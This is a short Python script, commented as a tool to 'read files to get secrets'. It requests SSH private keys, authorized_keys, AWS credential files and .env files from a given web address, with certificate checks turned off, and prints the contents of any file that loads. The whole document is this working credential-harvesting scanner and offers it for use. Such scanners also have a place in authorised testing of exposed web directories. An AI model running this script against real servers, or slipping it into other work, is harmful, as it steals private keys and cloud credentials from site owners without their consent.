

#read files to get secrets



import requests


def exposed_dir( url ):

 list_files = [

'/.ssh/id_rsa',
'/.ssh/authorized_keys',
'/.ssh/id_ed25519',
'/.aws/credentials',
'/.hermes/.env',
'/.env',


]


 for lf in list_files:
  try:

    r = requests.get(url + lf, verify=False, timeout=5)
    if r.status_code == 200:
      print(f"SECRET FOUND  {lf} , IN URL -> ::  {url}")
      print(r.text)



  except Exception as e:
    print(f"ERR {lf}: {e}")
